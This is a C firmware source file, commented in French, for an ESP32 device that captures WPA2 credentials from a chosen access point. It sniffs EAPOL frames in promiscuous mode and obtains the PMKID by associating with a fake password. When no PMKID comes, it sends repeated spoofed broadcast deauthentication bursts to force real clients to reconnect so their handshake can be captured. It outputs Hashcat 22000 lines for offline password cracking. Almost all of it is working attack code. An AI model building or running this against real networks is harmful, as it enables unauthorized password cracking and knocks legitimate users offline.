#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <string.h>
#include "esp_attr.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "app_config.h"
#include "eapol.h"
#include "radio.h"

// F15 : capture WPA2 unifiée. Une seule fenêtre d'écoute promiscuous sur le canal de l'AP cible
// alimente les deux extracteurs du format Hashcat 22000 :
//   - le PMKID lu dans l'EAPOL M1 (type 01). C'est le « fishing » d'hcxdumptool : l'ESP32
//     s'associe lui-même avec un mot de passe factice et l'AP renvoie le PMKID avant toute
//     vérification du mot de passe, sans couper de client ;
//   - la paire M1+M2 d'un vrai client (type 02), obtenue en réveillant les clients par des
//     rafales de deauth, quand l'AP n'annonce pas de PMKID.
// La fenêtre commence par le PMKID seul, puis enchaîne automatiquement sur le handshake dans la
// même session : le premier hash valide gagne.

static const char *TAG = "eapol";

/* En-tête 802.11. Le bit Order ajoute un champ HT Control de 4 octets après le champ QoS. */
#define FC_TYPE_MASK        0x000C
#define FC_TYPE_DATA_VAL    0x0008
#define FC_SUBTYPE_MASK     0x00F0
#define FC_QOS_FIRST        8          // subtypes 8..11 : QoS Data
#define FC_QOS_LAST         11
#define FC_TODS_MASK        0x0100
#define FC_FROMDS_MASK      0x0200
#define FC_ORDER_MASK       0x8000
#define HDR_LEN_BASE        24
#define HDR_LEN_QOS         2
#define HDR_LEN_HTCTRL      4

/* LLC-SNAP puis ethertype EAPOL (0x888E). */
#define LLC_SNAP_LEN        8
#define ETHER_TYPE_EAPOL_0  0x88
#define ETHER_TYPE_EAPOL_1  0x8E
#define EAPOL_HDR_LEN       4
#define EAPOL_TYPE_KEY      0x03

/* Descripteur EAPOL-Key (IEEE 802.11-2020 §12.7.2), offsets depuis le corps EAPOL-Key :
 * Descriptor Type(1) + Key Info(2) + Key Length(2) + Replay Counter(8) + Nonce(32) + IV(16)
 * + RSC(8) + Key ID(8) + MIC(16) + Data Length(2) + Key Data. */
#define EAPOL_KEY_DESC_RSN      0x02
#define EAPOL_KEY_INFO_OFF      1
#define EAPOL_KEY_REPLAY_OFF    5
#define EAPOL_KEY_REPLAY_LEN    8
#define EAPOL_KEY_NONCE_OFF     13
#define EAPOL_KEY_NONCE_LEN     32
#define EAPOL_KEY_MIC_OFF       77
#define EAPOL_KEY_MIC_LEN       16
#define EAPOL_KEY_DATA_LEN_OFF  93
#define EAPOL_KEY_DATA_OFF      95
#define EAPOL_KEY_MIN_LEN       (EAPOL_KEY_DATA_OFF + 2)

#define KEY_INFO_PAIRWISE   0x0008
#define KEY_INFO_INSTALL    0x0040
#define KEY_INFO_ACK        0x0080
#define KEY_INFO_MIC        0x0100

/* KDE constructeur portant le PMKID : 0xDD, longueur, OUI 00:0F:AC, type 4, puis 16 octets. */
#define KDE_TYPE_VENDOR     0xDD
#define KDE_OUI_0           0x00
#define KDE_OUI_1           0x0F
#define KDE_OUI_2           0xAC
#define KDE_OUI_TYPE_PMKID  0x04
#define KDE_HDR_LEN         6
#define KDE_MIN_LEN         20         // OUI(3) + type(1) + PMKID(16)

/* Trame de désauthentification brute émise par esp_wifi_80211_tx(). */
#define FC_DEAUTH           0x00C0
#define DEAUTH_HDR_LEN      26
#define DEAUTH_REASON_CLASS3 7         // même raison par défaut qu'aireplay-ng

/* Un seul M1 par client (clé : adresse STA) : plusieurs clients peuvent se reconnecter en même
 * temps après une rafale, et un M2 n'est valide que face au M1 du même client (même Replay
 * Counter). Les emplacements sont écrasés en rond quand ils sont tous pris. */
typedef struct {
    bool valid;
    uint8_t sta[6];
    uint8_t anonce[EAPOL_KEY_NONCE_LEN];
    uint8_t replay[EAPOL_KEY_REPLAY_LEN];
} m1_slot_t;

typedef struct {
    uint8_t target[6];                          // BSSID écouté
    volatile bool pmkid_found;
    uint8_t pmkid[PMKID_LEN];
    uint8_t pmkid_sta[6];
    m1_slot_t m1[EAPOL_M1_SLOTS];
    uint8_t m1_next;                            // prochain emplacement écrasé
    volatile bool hs_found;
    uint8_t hs_sta[6];
    uint8_t hs_anonce[EAPOL_KEY_NONCE_LEN];
    uint8_t hs_mic[EAPOL_KEY_MIC_LEN];
    uint8_t hs_eapol[HANDSHAKE_EAPOL_MAX];
    uint16_t hs_eapol_len;
} capture_state_t;

/* Écrit par le callback promiscuous (tâche Wi-Fi), lu par le travail après la fermeture de la
 * fenêtre d'écoute. */
static volatile bool s_listen;
static volatile bool s_accept_pmkid;
static volatile bool s_accept_hs;
static uint8_t s_own_mac[6];            // MAC de notre STA : son M1 donne un PMKID valide (calculé
                                        // par l'AP), mais son M2 est signé avec le faux mot de passe
static capture_state_t s_state;

/* Extrait la trame EAPOL-Key d'une trame data échangée avec le BSSID ciblé. */
static bool IRAM_ATTR extract_eapol(const wifi_promiscuous_pkt_t *pkt, const uint8_t target[6],
                                    const uint8_t **eapol, uint16_t *eapol_len, const uint8_t **sta)
{
    const uint16_t sig_len = pkt->rx_ctrl.sig_len;
    if (sig_len < HDR_LEN_BASE) {
        return false;
    }
    const uint8_t *f = pkt->payload;
    const uint16_t fc = (uint16_t)(f[0] | ((uint16_t)f[1] << 8));
    if ((fc & FC_TYPE_MASK) != FC_TYPE_DATA_VAL) {
        return false;
    }
    const uint8_t *bssid_addr;
    const uint8_t *sta_addr;
    if ((fc & FC_TODS_MASK) != 0 && (fc & FC_FROMDS_MASK) == 0) {          // STA -> AP (M2/M4)
        bssid_addr = f + 4;
        sta_addr = f + 10;
    } else if ((fc & FC_TODS_MASK) == 0 && (fc & FC_FROMDS_MASK) != 0) {   // AP -> STA (M1/M3)
        bssid_addr = f + 10;
        sta_addr = f + 4;
    } else {                                                              // IBSS : hors sujet ici
        bssid_addr = f + 16;
        sta_addr = f + 10;
    }
    if (memcmp(bssid_addr, target, 6) != 0) {
        return false;
    }
    uint16_t hdr_len = HDR_LEN_BASE;
    const uint16_t subtype = (uint16_t)((fc & FC_SUBTYPE_MASK) >> 4);
    if (subtype >= FC_QOS_FIRST && subtype <= FC_QOS_LAST) {
        hdr_len += HDR_LEN_QOS;
        if ((fc & FC_ORDER_MASK) != 0) {
            hdr_len += HDR_LEN_HTCTRL;
        }
    }
    if (sig_len <= (uint16_t)(hdr_len + LLC_SNAP_LEN + EAPOL_HDR_LEN)) {
        return false;
    }
    const uint8_t *p = f + hdr_len;
    if (p[0] != 0xAA || p[1] != 0xAA || p[2] != 0x03 ||
        p[6] != ETHER_TYPE_EAPOL_0 || p[7] != ETHER_TYPE_EAPOL_1) {
        return false;
    }
    const uint8_t *e = p + LLC_SNAP_LEN;
    const uint16_t len = (uint16_t)(sig_len - hdr_len - LLC_SNAP_LEN);
    if (len < EAPOL_HDR_LEN || e[1] != EAPOL_TYPE_KEY) {
        return false;
    }
    *eapol = e;
    *eapol_len = len;
    *sta = sta_addr;
    return true;
}

/* Cherche le KDE PMKID dans le Key Data d'un M1. Aucun log ici (tâche Wi-Fi). */
static bool IRAM_ATTR pmkid_scan(const uint8_t *key, uint16_t key_len, const uint8_t *sta)
{
    const uint16_t kdata_len = (uint16_t)(((uint16_t)key[EAPOL_KEY_DATA_LEN_OFF] << 8) |
                                          key[EAPOL_KEY_DATA_LEN_OFF + 1]);
    if (kdata_len < (uint16_t)(KDE_HDR_LEN + PMKID_LEN) ||
        key_len < (uint16_t)(EAPOL_KEY_DATA_OFF + kdata_len)) {
        return false;
    }
    const uint8_t *kd = key + EAPOL_KEY_DATA_OFF;
    for (uint16_t i = 0; (uint16_t)(i + KDE_HDR_LEN + PMKID_LEN) <= kdata_len; i++) {
        if (kd[i] != KDE_TYPE_VENDOR || kd[i + 1] < KDE_MIN_LEN ||
            kd[i + 2] != KDE_OUI_0 || kd[i + 3] != KDE_OUI_1 || kd[i + 4] != KDE_OUI_2 ||
            kd[i + 5] != KDE_OUI_TYPE_PMKID) {
            continue;
        }
        const uint8_t *pmkid = kd + i + KDE_HDR_LEN;
        bool nonzero = false;
        for (int k = 0; k < PMKID_LEN; k++) {
            if (pmkid[k] != 0) {
                nonzero = true;
                break;
            }
        }
        if (!nonzero) {
            return false;
        }
        memcpy(s_state.pmkid, pmkid, PMKID_LEN);
        memcpy(s_state.pmkid_sta, sta, 6);
        s_state.pmkid_found = true;
        return true;
    }
    return false;
}

/* Mémorise l'ANonce et le Replay Counter du M1, par client. Aucun log ici (tâche Wi-Fi). */
static void IRAM_ATTR m1_store(const uint8_t *key, const uint8_t *sta)
{
    m1_slot_t *slot = NULL;
    for (int i = 0; i < EAPOL_M1_SLOTS; i++) {
        if (s_state.m1[i].valid && memcmp(s_state.m1[i].sta, sta, 6) == 0) {
            slot = &s_state.m1[i];
            break;
        }
    }
    if (slot == NULL) {
        for (int i = 0; i < EAPOL_M1_SLOTS; i++) {
            if (!s_state.m1[i].valid) {
                slot = &s_state.m1[i];
                break;
            }
        }
    }
    if (slot == NULL) {
        slot = &s_state.m1[s_state.m1_next];
        s_state.m1_next = (uint8_t)((s_state.m1_next + 1) % EAPOL_M1_SLOTS);
    }
    memcpy(slot->sta, sta, 6);
    memcpy(slot->replay, key + EAPOL_KEY_REPLAY_OFF, EAPOL_KEY_REPLAY_LEN);
    memcpy(slot->anonce, key + EAPOL_KEY_NONCE_OFF, EAPOL_KEY_NONCE_LEN);
    slot->valid = true;
}

/* Valide le M2 face au M1 du même client (Replay Counter identique) et garde la trame EAPOL
 * complète, MIC remis à zéro (le format 22000 le recalcule). Aucun log ici (tâche Wi-Fi). */
static void IRAM_ATTR m2_match(const uint8_t *eapol, uint16_t eapol_len, const uint8_t *key,
                               const uint8_t *sta)
{
    if (eapol_len > HANDSHAKE_EAPOL_MAX) {
        return;
    }
    for (int i = 0; i < EAPOL_M1_SLOTS; i++) {
        const m1_slot_t *slot = &s_state.m1[i];
        if (!slot->valid || memcmp(slot->sta, sta, 6) != 0) {
            continue;
        }
        if (memcmp(key + EAPOL_KEY_REPLAY_OFF, slot->replay, EAPOL_KEY_REPLAY_LEN) != 0) {
            continue;
        }
        memcpy(s_state.hs_sta, sta, 6);
        memcpy(s_state.hs_anonce, slot->anonce, EAPOL_KEY_NONCE_LEN);
        memcpy(s_state.hs_mic, key + EAPOL_KEY_MIC_OFF, EAPOL_KEY_MIC_LEN);
        memcpy(s_state.hs_eapol, eapol, eapol_len);
        memset(s_state.hs_eapol + EAPOL_HDR_LEN + EAPOL_KEY_MIC_OFF, 0, EAPOL_KEY_MIC_LEN);
        s_state.hs_eapol_len = eapol_len;
        s_state.hs_found = true;
        return;
    }
}

/* Callback promiscuous (tâche Wi-Fi) : M1 -> PMKID + mémorisation de l'ANonce ; M2 -> paire. */
static void IRAM_ATTR capture_rx_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_listen) {
        return;
    }
    const bool pmkid_done = !s_accept_pmkid || s_state.pmkid_found;
    const bool hs_done = !s_accept_hs || s_state.hs_found;
    if (pmkid_done && hs_done) {
        return;
    }
    if (type != WIFI_PKT_DATA) {
        return;
    }
    const uint8_t *eapol;
    uint16_t eapol_len;
    const uint8_t *sta;
    if (!extract_eapol((const wifi_promiscuous_pkt_t *)buf, s_state.target, &eapol, &eapol_len,
                       &sta)) {
        return;
    }
    const uint8_t *key = eapol + EAPOL_HDR_LEN;
    const uint16_t key_len = (uint16_t)(eapol_len - EAPOL_HDR_LEN);
    if (key_len < EAPOL_KEY_MIN_LEN || key[0] != EAPOL_KEY_DESC_RSN) {
        return;
    }
    const uint16_t info = (uint16_t)(((uint16_t)key[EAPOL_KEY_INFO_OFF] << 8) |
                                     key[EAPOL_KEY_INFO_OFF + 1]);
    if ((info & KEY_INFO_PAIRWISE) == 0) {
        return;
    }
    const bool ack = (info & KEY_INFO_ACK) != 0;
    const bool mic = (info & KEY_INFO_MIC) != 0;
    const bool install = (info & KEY_INFO_INSTALL) != 0;
    const bool own = memcmp(sta, s_own_mac, 6) == 0;
    if (ack && !mic && !install) {                                     // M1 (AP -> STA)
        if (!pmkid_done) {
            (void)pmkid_scan(key, key_len, sta);
        }
        // Notre propre association factice produit aussi un M1, mais son M2 serait signé avec le
        // faux mot de passe : il ne doit jamais devenir un hash de handshake.
        if (!hs_done && !own) {
            m1_store(key, sta);
        }
        return;
    }
    if (!ack && mic && !install && !hs_done && !own) {                 // M2 (STA -> AP)
        m2_match(eapol, eapol_len, key, sta);
    }
}

/* MAC localement administrée (bit 1) et non multicast (bit 0) : évite de s'associer avec
 * l'adresse permanente de la carte sans prétendre à une source cryptographique. */
static void randomize_mac(uint8_t mac[6])
{
    const uint32_t r1 = esp_random();
    const uint32_t r2 = esp_random();
    mac[0] = (uint8_t)((r1 & 0xFE) | 0x02);
    mac[1] = (uint8_t)(r1 >> 8);
    mac[2] = (uint8_t)(r1 >> 16);
    mac[3] = (uint8_t)(r1 >> 24);
    mac[4] = (uint8_t)(r2);
    mac[5] = (uint8_t)(r2 >> 8);
}

/* Petite ligne Hashcat 22000, construite sans déborder du tampon. */
typedef struct {
    char *buf;
    size_t cap;
    size_t pos;
} hc_line_t;

static void hc_str(hc_line_t *l, const char *s)
{
    while (*s != '\0' && l->pos + 1 < l->cap) {
        l->buf[l->pos++] = *s++;
    }
    l->buf[l->pos < l->cap ? l->pos : l->cap - 1] = '\0';
}

static void hc_hex(hc_line_t *l, const uint8_t *data, size_t len)
{
    static const char HEX[] = "0123456789abcdef";
    for (size_t i = 0; i < len && l->pos + 2 < l->cap; i++) {
        l->buf[l->pos++] = HEX[data[i] >> 4];
        l->buf[l->pos++] = HEX[data[i] & 0x0F];
    }
    l->buf[l->pos < l->cap ? l->pos : l->cap - 1] = '\0';
}

/* Hashcat 22000 type 01 : WPA*01*PMKID*BSSID*STA*SSID***MESSAGE_PAIR (01 = PMKID seul).
 * L'ESSID est en hexadécimal, ce qui couvre les noms non imprimables. */
static void format_pmkid(eapol_capture_t *out, const char *ssid)
{
    hc_line_t l = { out->hash, sizeof out->hash, 0 };
    out->hash[0] = '\0';
    hc_str(&l, "WPA*01*");
    hc_hex(&l, s_state.pmkid, PMKID_LEN);
    hc_str(&l, "*");
    hc_hex(&l, out->bssid, 6);
    hc_str(&l, "*");
    hc_hex(&l, s_state.pmkid_sta, 6);
    hc_str(&l, "*");
    hc_hex(&l, (const uint8_t *)ssid, strlen(ssid));
    hc_str(&l, "***01");
    memcpy(out->sta, s_state.pmkid_sta, 6);
    out->type = EAPOL_CAP_PMKID;
}

/* Hashcat 22000 type 02 : WPA*02*MIC*BSSID*STA*SSID*ANONCE*EAPOL*MESSAGE_PAIR (00 = paire
 * M1+M2 fraîche). */
static void format_handshake(eapol_capture_t *out, const char *ssid)
{
    hc_line_t l = { out->hash, sizeof out->hash, 0 };
    out->hash[0] = '\0';
    hc_str(&l, "WPA*02*");
    hc_hex(&l, s_state.hs_mic, EAPOL_KEY_MIC_LEN);
    hc_str(&l, "*");
    hc_hex(&l, out->bssid, 6);
    hc_str(&l, "*");
    hc_hex(&l, s_state.hs_sta, 6);
    hc_str(&l, "*");
    hc_hex(&l, (const uint8_t *)ssid, strlen(ssid));
    hc_str(&l, "*");
    hc_hex(&l, s_state.hs_anonce, EAPOL_KEY_NONCE_LEN);
    hc_str(&l, "*");
    hc_hex(&l, s_state.hs_eapol, s_state.hs_eapol_len);
    hc_str(&l, "*00");
    memcpy(out->sta, s_state.hs_sta, 6);
    out->type = EAPOL_CAP_HANDSHAKE;
}

/* Fixe le canal et le relit : après une session de scan, le pilote peut refuser le changement
 * tant qu'une bascule est en cours. Sans le bon canal, ni M1 ni M2 ne peuvent être capturés. */
static esp_err_t channel_set(uint8_t channel)
{
    esp_err_t err = ESP_FAIL;
    for (int attempt = 0; attempt < EAPOL_CHANNEL_RETRY; attempt++) {
        err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
        if (err == ESP_OK) {
            uint8_t primary = 0;
            wifi_second_chan_t second = WIFI_SECOND_CHAN_NONE;
            if (esp_wifi_get_channel(&primary, &second) == ESP_OK && primary == channel) {
                return ESP_OK;
            }
            err = ESP_ERR_INVALID_STATE;       // le pilote est resté sur un autre canal
        }
        vTaskDelay(pdMS_TO_TICKS(EAPOL_CHANNEL_RETRY_MS));
        radio_wdt_reset();
    }
    return err;
}

/* L'association est relancée quelques fois : après la déconnexion d'un travail précédent, le
 * pilote peut encore refuser esp_wifi_connect() un court instant. */
static bool sta_connect(void)
{
    for (int attempt = 0; attempt < EAPOL_CONNECT_RETRY; attempt++) {
        const esp_err_t err = esp_wifi_connect();
        if (err == ESP_OK) {
            return true;
        }
        ESP_LOGW(TAG, "capture : association refusée (%s), nouvel essai", esp_err_to_name(err));
        vTaskDelay(pdMS_TO_TICKS(EAPOL_CHANNEL_RETRY_MS));
        radio_wdt_reset();
    }
    return false;
}

static bool m1_seen(void)
{
    for (int i = 0; i < EAPOL_M1_SLOTS; i++) {
        if (s_state.m1[i].valid) {
            return true;
        }
    }
    return false;
}

/* Rafale de deauth broadcast usurpant l'AP : réveille les clients déjà associés pour observer
 * leur 4-way handshake (technique aircrack-ng). Trame de gestion non ACKée, d'où la répétition. */
static void deauth_burst(const uint8_t bssid[6], uint16_t *seq)
{
    static const uint8_t bcast[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    uint8_t frame[DEAUTH_HDR_LEN];
    bool warned = false;
    for (int i = 0; i < HANDSHAKE_DEAUTH_BURST; i++) {
        memset(frame, 0, sizeof frame);
        frame[0] = (uint8_t)(FC_DEAUTH & 0xFF);
        frame[1] = (uint8_t)(FC_DEAUTH >> 8);
        memcpy(frame + 4, bcast, 6);                   // destinataire : tous les clients
        memcpy(frame + 10, bssid, 6);                  // émetteur : l'AP usurpé
        memcpy(frame + 16, bssid, 6);                  // BSSID
        frame[22] = (uint8_t)((*seq & 0x0F) << 4);
        frame[23] = (uint8_t)(*seq >> 4);
        (*seq)++;
        frame[24] = DEAUTH_REASON_CLASS3;
        const esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
        if (err != ESP_OK && !warned) {
            warned = true;                             // une seule ligne par rafale
            ESP_LOGW(TAG, "capture : deauth non transmis (%s)", esp_err_to_name(err));
        }
        if (i + 1 < HANDSHAKE_DEAUTH_BURST) {
            vTaskDelay(pdMS_TO_TICKS(HANDSHAKE_DEAUTH_MS));
        }
    }
}

typedef struct {
    uint8_t bssid[6];
    const char *ssid;
    uint8_t channel;
    uint32_t timeout_s;
    bool want_pmkid;
    bool want_handshake;
    uint32_t pmkid_window_s;       // fenêtre PMKID avant le repli handshake
} capture_cfg_t;

static esp_err_t capture_validate(const uint8_t bssid[6], const char *ssid, uint8_t channel,
                                  eapol_capture_t *out)
{
    if (bssid == NULL || ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32 || out == NULL) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    memset(out, 0, sizeof *out);
    return ESP_OK;
}

static esp_err_t capture_run(const capture_cfg_t *cfg, eapol_capture_t *out)
{
    bool want_pmkid = cfg->want_pmkid;
    const bool want_hs = cfg->want_handshake;
    bool mac_set = false;
    bool configured = false;
    bool promisc = false;
    bool armed = false;            // fenêtre d'écoute ouverte : s_state est à jour
    wifi_config_t w = { 0 };
    uint8_t orig_mac[6];

    memcpy(out->bssid, cfg->bssid, 6);

    esp_err_t err = esp_wifi_get_mac(WIFI_IF_STA, orig_mac);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "capture : MAC d'origine illisible (%s)", esp_err_to_name(err));
        return err;
    }

    uint8_t rnd_mac[6];
    randomize_mac(rnd_mac);
    err = esp_wifi_set_mac(WIFI_IF_STA, rnd_mac);
    if (err == ESP_OK) {
        mac_set = true;
    } else {
        // Non bloquant : l'association reste possible, et la STA publiée dans le hash est de
        // toute façon relue dans la trame capturée, jamais supposée.
        ESP_LOGW(TAG, "capture : MAC aléatoire refusée (%s), MAC permanente conservée",
                 esp_err_to_name(err));
    }

    err = channel_set(cfg->channel);
    if (err != ESP_OK) {
        if (!want_pmkid) {
            // Sans association pour recadrer la radio, une capture handshake sur le mauvais canal
            // est un échec silencieux : on abandonne.
            ESP_LOGE(TAG, "capture : canal %u indisponible (%s)", (unsigned)cfg->channel,
                     esp_err_to_name(err));
            goto cleanup;
        }
        // L'association qui suit recadre la radio sur le canal de l'AP : ne pas tout perdre pour
        // un refus transitoire du pilote (bascule de bande juste après une session de scan).
        ESP_LOGW(TAG, "capture : canal %u non confirmé (%s), l'association recadre",
                 (unsigned)cfg->channel, esp_err_to_name(err));
        err = ESP_OK;
    }

    if (want_pmkid) {
        strlcpy((char *)w.sta.ssid, cfg->ssid, sizeof w.sta.ssid);
        strlcpy((char *)w.sta.password, PMKID_FAKE_PASS, sizeof w.sta.password);
        w.sta.bssid_set = true;
        memcpy(w.sta.bssid, cfg->bssid, 6);
        w.sta.channel = cfg->channel;
        w.sta.threshold.authmode = WIFI_AUTH_OPEN;      // l'AP décide du mode réel
        err = esp_wifi_set_config(WIFI_IF_STA, &w);
        if (err == ESP_OK) {
            configured = true;
        } else {
            ESP_LOGW(TAG, "capture : configuration STA refusée (%s)%s", esp_err_to_name(err),
                     want_hs ? ", repli handshake seul" : "");
            want_pmkid = false;
            if (!want_hs) {
                goto cleanup;
            }
        }
    }

    memset(&s_state, 0, sizeof s_state);
    memcpy(s_state.target, cfg->bssid, 6);
    memcpy(s_own_mac, mac_set ? rnd_mac : orig_mac, 6);
    s_accept_pmkid = want_pmkid;
    s_accept_hs = want_hs;

    // Les puces Wi-Fi 6 (ESP32-C5) livrent les trames data agrégées sous leurs propres masques :
    // les inclure évite de rater un EAPOL encapsulé en MPDU/AMPDU.
    const wifi_promiscuous_filter_t filt = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_DATA_MPDU |
                       WIFI_PROMIS_FILTER_MASK_DATA_AMPDU,
    };
    err = esp_wifi_set_promiscuous_filter(&filt);
    if (err == ESP_OK) {
        err = esp_wifi_set_promiscuous_rx_cb(capture_rx_cb);
    }
    if (err == ESP_OK) {
        err = esp_wifi_set_promiscuous(true);
    }
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "capture : mode promiscuous refusé (%s)", esp_err_to_name(err));
        esp_wifi_set_promiscuous_rx_cb(NULL);
        esp_wifi_set_promiscuous(false);
        goto cleanup;
    }
    promisc = true;
    armed = true;
    s_listen = true;

    if (configured && !sta_connect()) {
        ESP_LOGW(TAG, "capture : association impossible, PMKID improbable (handshake conservé)");
    }

    ESP_LOGW(TAG, "capture : %02x:%02x:%02x:%02x:%02x:%02x « %s » canal %u, %u s%s%s",
             (unsigned)cfg->bssid[0], (unsigned)cfg->bssid[1], (unsigned)cfg->bssid[2],
             (unsigned)cfg->bssid[3], (unsigned)cfg->bssid[4], (unsigned)cfg->bssid[5],
             cfg->ssid, (unsigned)cfg->channel, (unsigned)cfg->timeout_s,
             want_pmkid ? ", PMKID d'abord" : "", want_hs ? " + handshake" : "");

    uint32_t pmkid_s = want_pmkid ? cfg->pmkid_window_s : 0;
    if (pmkid_s > cfg->timeout_s) {
        pmkid_s = cfg->timeout_s;
    }
    const int64_t start = esp_timer_get_time();
    const int64_t hs_at = start + (int64_t)pmkid_s * 1000000;
    const int64_t end = start + (int64_t)cfg->timeout_s * 1000000;
    int64_t last_burst = 0;
    uint16_t seq = 0;
    bool fallback_logged = false;

    while (!radio_should_stop()) {
        if (want_pmkid && s_state.pmkid_found) {
            break;
        }
        if (want_hs && s_state.hs_found) {
            break;
        }
        const int64_t now = esp_timer_get_time();
        if (now >= end) {
            break;
        }
        if (want_hs && now >= hs_at) {
            if (configured) {
                // Libérer l'association factice avant les rafales : l'émission de trames brutes
                // et l'écoute des vrais clients redeviennent prioritaires.
                esp_wifi_disconnect();
                memset(&w, 0, sizeof w);               // pas de reconnexion automatique
                esp_wifi_set_config(WIFI_IF_STA, &w);
                configured = false;
                vTaskDelay(pdMS_TO_TICKS(EAPOL_CHANNEL_RETRY_MS));
                radio_wdt_reset();
            }
            if (!fallback_logged) {
                fallback_logged = true;
                ESP_LOGW(TAG, "capture : aucun PMKID reçu, repli handshake M1+M2");
            }
            // Une fois un M1 vu, plus de rafale : un nouveau deauth ferait repartir le client de
            // zéro au lieu de laisser arriver son M2.
            if (!m1_seen() &&
                (last_burst == 0 || (now - last_burst) >= (int64_t)HANDSHAKE_REBURST_MS * 1000)) {
                deauth_burst(cfg->bssid, &seq);
                last_burst = esp_timer_get_time();
            }
        }
        vTaskDelay(pdMS_TO_TICKS(HANDSHAKE_POLL_MS));
        radio_wdt_reset();
    }

cleanup:
    // Fermer la fenêtre d'écoute AVANT de relire l'état : plus aucun callback ne peut l'écrire.
    s_listen = false;
    if (promisc) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
    }
    if (configured) {
        esp_wifi_disconnect();
        memset(&w, 0, sizeof w);                       // pas de reconnexion automatique après le travail
        esp_wifi_set_config(WIFI_IF_STA, &w);
    }
    if (mac_set) {
        const esp_err_t restore = esp_wifi_set_mac(WIFI_IF_STA, orig_mac);
        if (restore != ESP_OK) {
            ESP_LOGE(TAG, "capture : restauration de la MAC impossible (%s)",
                     esp_err_to_name(restore));
        }
    }
    esp_netif_t *ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");   // clé de ESP_NETIF_DEFAULT_PPP()
    if (ppp != NULL) {
        esp_netif_set_default_netif(ppp);              // la 4G redevient la route par défaut (F15-T5)
    }

    if (armed && want_pmkid && s_state.pmkid_found) {
        format_pmkid(out, cfg->ssid);
        ESP_LOGW(TAG, "capture : PMKID de « %s » (WPA*01*)", cfg->ssid);
        return ESP_OK;
    }
    if (armed && want_hs && s_state.hs_found) {
        format_handshake(out, cfg->ssid);
        ESP_LOGW(TAG, "capture : paire M1+M2 de « %s » (WPA*02*, %u o EAPOL)", cfg->ssid,
                 (unsigned)s_state.hs_eapol_len);
        return ESP_OK;
    }
    if (err != ESP_OK) {
        return err;
    }
    ESP_LOGW(TAG, "capture : aucun hash PMKID ni handshake pour « %s » en %u s", cfg->ssid,
             (unsigned)cfg->timeout_s);
    return ESP_ERR_NOT_FOUND;
}

esp_err_t eapol_pmkid_capture(const uint8_t bssid[6], const char *ssid, uint8_t channel,
                              uint32_t timeout_s, eapol_capture_t *out)
{
    esp_err_t err = capture_validate(bssid, ssid, channel, out);
    if (err != ESP_OK) {
        return err;
    }
    if (timeout_s == 0) {
        timeout_s = PMKID_TIMEOUT_S;
    }
    if (timeout_s > PMKID_TIMEOUT_MAX_S) {
        timeout_s = PMKID_TIMEOUT_MAX_S;
    }
    capture_cfg_t cfg = { 0 };
    memcpy(cfg.bssid, bssid, 6);
    cfg.ssid = ssid;
    cfg.channel = channel;
    cfg.timeout_s = timeout_s;
    cfg.want_pmkid = true;
    return capture_run(&cfg, out);
}

esp_err_t eapol_handshake_capture(const uint8_t bssid[6], const char *ssid, uint8_t channel,
                                  uint32_t timeout_s, eapol_capture_t *out)
{
    esp_err_t err = capture_validate(bssid, ssid, channel, out);
    if (err != ESP_OK) {
        return err;
    }
    if (timeout_s == 0) {
        timeout_s = HANDSHAKE_TIMEOUT_S;
    }
    if (timeout_s > HANDSHAKE_MAX_S) {
        timeout_s = HANDSHAKE_MAX_S;
    }
    capture_cfg_t cfg = { 0 };
    memcpy(cfg.bssid, bssid, 6);
    cfg.ssid = ssid;
    cfg.channel = channel;
    cfg.timeout_s = timeout_s;
    cfg.want_handshake = true;
    return capture_run(&cfg, out);
}

esp_err_t eapol_capture_wpa(const uint8_t bssid[6], const char *ssid, uint8_t channel,
                            uint32_t timeout_s, eapol_capture_t *out)
{
    esp_err_t err = capture_validate(bssid, ssid, channel, out);
    if (err != ESP_OK) {
        return err;
    }
    if (timeout_s == 0) {
        timeout_s = CAPTURE_TIMEOUT_S;
    }
    if (timeout_s > CAPTURE_MAX_S) {
        timeout_s = CAPTURE_MAX_S;
    }
    capture_cfg_t cfg = { 0 };
    memcpy(cfg.bssid, bssid, 6);
    cfg.ssid = ssid;
    cfg.channel = channel;
    cfg.timeout_s = timeout_s;
    cfg.want_pmkid = true;
    cfg.want_handshake = true;
    cfg.pmkid_window_s = PMKID_PHASE_S;
    return capture_run(&cfg, out);
}
